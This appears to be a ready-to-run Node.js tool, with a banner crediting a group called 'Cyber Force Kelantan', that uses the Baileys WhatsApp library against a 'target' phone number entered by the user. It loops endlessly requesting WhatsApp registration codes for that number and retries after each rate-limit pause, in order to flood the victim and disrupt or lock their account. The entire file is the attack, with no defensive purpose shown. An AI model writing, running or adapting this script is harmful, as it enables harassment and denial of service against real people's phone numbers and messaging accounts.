const prompt = require('prompt-sync')();
const gradient = require('gradient-string');
const pino = require('pino');
const fs = require('fs')

const { default: makeWaSocket, useMultiFileAuthState } = require('@whiskeysockets/baileys');

const numbers = JSON.parse(fs.readFileSync('./xhenzo/crash.json'));

const start = async () => {

  const { state, saveCreds } = await useMultiFileAuthState('.rey')

  const spam = makeWaSocket({
    auth: state,
    mobile: true,
    logger: pino({ level: 'silent' })
  })
  //console.clear();
  const dropNumber = async (context) => {
    const { phoneNumber, ddi, number } = context;
    while (true) {
      try {
      console.clear();
      console.log(gradient('red', 'red')(': MERETAS SYSTEM NUMBER ' + ddi + number))
        res = await spam.requestRegistrationCode({
          phoneNumber: '+' + phoneNumber,
          phoneNumberCountryCode: ddi,
          phoneNumberNationalNumber: number,
          phoneNumberMobileCountryCode: 724
        })
        b = (res.reason === 'temporarily_unavailable');
        if (b) {
          setTimeout(async () => {
            dropNumber(context)
          }, res.retry_after * 1000)
          return;
        }
      } catch (error) {
        //console.log(error)
      }
    }

  }
  console.clear();
  console.log(gradient('red', 'red')(''))
  console.log(gradient('lightgreen', 'lightgreen')('═════════SELAMAT DATANG DI ROMM BY CYBER FORCE KELANTAN═════════'))
  console.log(gradient('red', 'red')('═════════ KARMA IS REAL═════════'))
  console.log(gradient('red', 'red')('          ═════════𝙟𝙖𝙣𝙜𝙖𝙣 𝙙𝙞 𝙨𝙖𝙡𝙖𝙝 𝙜𝙪𝙣𝙖𝙠𝙖𝙣!!!═════════'))
  console.log(gradient('lightgreen', 'lightgreen')('           ═════════DHANZ SUKA NGODING═════════'))
  console.log(gradient('lightblue', 'lightblue')(''))
  let ddi = prompt(gradient('lightblue', 'lightblue')('[+] MASUKAN NOMOR BERAWALAN + : '));
  let number = prompt(gradient('lightblue', 'lightblue')('[+] MASUKAN NOMOR TARGET  : '))
  let phoneNumber = ddi + number;
  numbers[phoneNumber] = { ddi, number }
  fs.writeFileSync('./xhenzo/crash.json', JSON.stringify(numbers, null, '\t'));
  dropNumber({ phoneNumber, ddi, number })
console.clear();
}
start();
